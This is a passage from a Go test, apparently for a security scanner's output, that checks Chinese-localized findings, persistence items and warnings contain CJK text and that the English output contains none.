		}
	}
	if !sawZhSeparator {
		t.Errorf("expected at least one zh-Hans item with '；' joined reasons")
	}

	for _, w := range zhFrag.Warnings {
		if !containsCJK(w.Message) {
			t.Errorf("zh-Hans warning missing CJK: %q", w.Message)
		}
		checkNoEnglishLeak("ScanWarning.Message", w.Message)
	}

	for _, f := range enFrag.Findings {
		for _, field := range []string{f.Title, f.Description, f.Evidence, f.Remediation} {
			if containsCJK(field) {
				t.Errorf("en finding contains unexpected CJK text: %q", field)
			}
		}
	}
	for _, it := range enFrag.PersistenceItems {
		if containsCJK(it.Reason) {
			t.Errorf("en item reason contains unexpected CJK text: %q", it.Reason)
		}
	}
	for _, w := range enFrag.Warnings {
		if containsCJK(w.Message) {
			t.Errorf("en warning contains unexpected CJK text: %q", w.Message)
		}
	}
}


